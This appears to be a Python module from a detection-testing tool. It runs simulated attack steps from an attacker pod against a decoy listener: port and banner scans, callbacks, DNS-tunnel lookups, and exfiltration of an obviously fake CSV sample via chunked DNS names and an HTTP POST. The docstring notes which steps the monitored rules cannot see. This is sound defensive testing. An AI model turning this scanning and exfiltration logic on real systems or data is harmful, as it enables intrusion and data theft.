"""Feature 71: fixed actions for the network steps, run from an attacker pod.

Feature 79 adds the two exfiltration steps at the end of this module: the same attacker pod
and the same listener, carrying a small, fixed, obviously fake data sample instead of the
noise the other steps send.

Each step is a fixed list of actions against the listener in :mod:`tremor.decoy_net`, and
against nothing else. No action names a destination: the runner supplies the listener's
address, and the attacker pod's egress policy allows only the listener.

- ``net-port-scan``: connect to a range of ports (ARTEXXETRA's port-scan rule).
- ``net-service-scan``: read the banner from a few open ports and ask the HTTP one for its
  headers. No rule watches this.
- ``net-outbound-call``: post a small body to a server the pod has no reason to call. No rule
  can see it, as ARTEXXETRA's rules for this need a public destination or days of learning.
- ``net-callback``: one request back to the listener carrying a marker, as an out-of-band
  callback would. Not watched, for the same reason.
- ``net-dns-lookups``: many long names under one reserved domain, sent to the listener as
  resolver (ARTEXXETRA's dns-tunnel rule). The cluster's resolver is never used.
- ``net-exfil-dns``: the fake sample below, base32-encoded and split into chunks, sent as the
  same shape of lookup as ``net-dns-lookups`` (ARTEXXETRA's dns-tunnel rule watches this too,
  the same way: by volume, not content). The difference is what is being modelled: a real
  tunnel carrying stolen data out, not an arbitrary volume of noise.
- ``net-exfil-upload``: the fake sample, whole, as the body of one POST to the listener. No
  rule watches a successful upload's content or size; ARTEXXETRA has nothing like a DLP check
  on an upload's content (checked in its repository, 2026-12-30). A rule for this would need
  to watch a POST whose body holds a recognisable sensitive-data pattern, or whose size is
  far above what that source has ever sent, neither of which ARTEX's rules do today.

The attacker pod runs :data:`NET_PROBE_SCRIPT` with one list as its argument, so nothing a
run writes can change what is sent.
"""

from __future__ import annotations

import base64
import hashlib
import json
from typing import Any

from tremor.attack_setup import PROBE_SA, probe_pod
from tremor.decoy_net import DNS_PORT, HTTP_PORT, SCAN_PORTS
from tremor.decoy_web import attacker_labels

NET_STEPS: tuple[str, ...] = (
    "net-port-scan",
    "net-service-scan",
    "net-outbound-call",
    "net-callback",
    "net-dns-lookups",
    "net-exfil-dns",
    "net-exfil-upload",
)

#: ``.invalid`` is reserved, so these names resolve nowhere.
_DNS_DOMAIN = "tremor-decoy.invalid"
_DNS_NAMES = tuple(
    f"{hashlib.sha256(f'tremor-{i}'.encode()).hexdigest()[:48]}.{_DNS_DOMAIN}" for i in range(40)
)

#: A small, fixed, obviously fake sample: never read from the cluster or the machine. The
#: made-up email addresses use the same reserved domain as the rest of this module.
FAKE_EXFIL_SAMPLE = (
    b"id,name,email,note\n"
    b"1,FAKE Jane Doe,jane.fake@example.invalid,THIS IS FAKE TEST DATA - no real customer\n"
    b"2,FAKE John Smith,john.fake@example.invalid,THIS IS FAKE TEST DATA - no real customer\n"
)
#: ``FAKE_EXFIL_SAMPLE``, base32-encoded (lower case, unpadded) and split into fixed-length
#: chunks, wrapping around so every chunk is the same length (and so every DNS name built
#: from one is the same length too).
_EXFIL_CHUNK_SIZE = 24
_EXFIL_ENCODED = base64.b32encode(FAKE_EXFIL_SAMPLE).decode("ascii").rstrip("=").lower()
_EXFIL_CHUNK_COUNT = -(-len(_EXFIL_ENCODED) // _EXFIL_CHUNK_SIZE)  # ceil
_EXFIL_WRAPPED = _EXFIL_ENCODED * 2
_EXFIL_CHUNKS = tuple(
    _EXFIL_WRAPPED[i * _EXFIL_CHUNK_SIZE : (i + 1) * _EXFIL_CHUNK_SIZE]
    for i in range(_EXFIL_CHUNK_COUNT)
)
#: Same shape as ``_DNS_NAMES`` (40 names, each 50+ characters, under one domain), but under
#: its own label so a listener's log tells the two steps apart, and carrying the sample's
#: chunks, numbered so repeats of the same chunk still make distinct names.
_EXFIL_DNS_DOMAIN = f"exfil.{_DNS_DOMAIN}"
_EXFIL_DNS_NAMES = tuple(
    f"{i:02d}-{_EXFIL_CHUNKS[i % len(_EXFIL_CHUNKS)]}.{_EXFIL_DNS_DOMAIN}" for i in range(40)
)
#: ``FAKE_EXFIL_SAMPLE``, base64-encoded for the ``raw-http`` action, which sends it whole.
_EXFIL_UPLOAD_B64 = base64.b64encode(FAKE_EXFIL_SAMPLE).decode("ascii")

_ACTIONS: dict[str, tuple[tuple[Any, ...], ...]] = {
    "net-port-scan": tuple(("connect", port) for port in SCAN_PORTS),
    "net-service-scan": (
        *(("banner", port) for port in range(HTTP_PORT + 1, HTTP_PORT + 7)),
        ("http", HTTP_PORT, "HEAD", "/", 0),
    ),
    "net-outbound-call": (("http", HTTP_PORT, "POST", "/upload", 1024),),
    "net-callback": (("http", HTTP_PORT, "GET", "/callback/tremor-decoy", 0),),
    "net-dns-lookups": tuple(("dns", DNS_PORT, name) for name in _DNS_NAMES),
    "net-exfil-dns": tuple(("dns", DNS_PORT, name) for name in _EXFIL_DNS_NAMES),
    "net-exfil-upload": (("raw-http", HTTP_PORT, "POST", "/exfil", _EXFIL_UPLOAD_B64),),
}


def actions(step: str) -> tuple[tuple[Any, ...], ...]:
    """The fixed actions a network step takes, in order. Raises KeyError for any other name."""
    return _ACTIONS[step]


#: Runs inside the attacker pod. It takes the actions as JSON, then the listener's address and
#: HTTP port. It waits for the listener, takes each action and prints one JSON line with the
#: result. A port that does not answer is "closed", which is a normal result for a scan.
NET_PROBE_SCRIPT = """\
import base64, json, socket, struct, sys, time
actions = json.loads(sys.argv[1])
host, http_port = sys.argv[2], int(sys.argv[3])

def connect(port, timeout=2):
    return socket.create_connection((host, port), timeout=timeout)

def send_body(port, method, path, body):
    head = "%s %s HTTP/1.1\\r\\nHost: decoy\\r\\nContent-Length: %d\\r\\n\\r\\n" % (
        method, path, len(body))
    with connect(port) as sock:
        sock.sendall(head.encode() + body)
        if not sock.recv(64).startswith(b"HTTP/1.1 200"):
            raise OSError("no answer")

def http(port, method, path, size):
    send_body(port, method, path, b"x" * size)

def raw_http(port, method, path, body_b64):
    send_body(port, method, path, base64.b64decode(body_b64))

def dns(port, name):
    question = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\\0"
    packet = struct.pack("!HHHHHH", 0x5452, 0x0100, 1, 0, 0, 0) + question + b"\\0\\1\\0\\1"
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(2)
        sock.sendto(packet, (host, port))
        sock.recvfrom(512)

for _ in range(60):
    try:
        http(http_port, "GET", "/healthz", 0)
        break
    except OSError:
        time.sleep(2)
else:
    print(json.dumps({"error": "target did not answer"}), flush=True)
    sys.exit(1)

for action in actions:
    kind, port = action[0], action[1]
    status = "ok"
    try:
        if kind == "connect":
            connect(port, 1).close()
        elif kind == "banner":
            with connect(port) as sock:
                if not sock.recv(64):
                    raise OSError("no banner")
        elif kind == "http":
            http(port, action[2], action[3], action[4])
        elif kind == "raw-http":
            raw_http(port, action[2], action[3], action[4])
        else:
            dns(port, action[2])
    except OSError:
        status = "closed"
    print(json.dumps({"action": kind, "port": port, "status": status}), flush=True)
"""


def net_probe_pod(
    namespace: str,
    *,
    name: str,
    image: str,
    api_group: str,
    step: str,
    target_ip: str,
) -> dict[str, Any]:
    """The attacker pod for one network step: labelled so the listener admits it, run once,
    with no token and no privileges. The runner deletes it afterwards."""
    command = [
        "python3",
        "-c",
        NET_PROBE_SCRIPT,
        json.dumps([list(a) for a in actions(step)]),
        target_ip,
        str(HTTP_PORT),
    ]
    pod = probe_pod(namespace, name=name, image=image, command=command, service_account=PROBE_SA)
    pod["metadata"]["labels"] = dict(attacker_labels(api_group))
    return pod
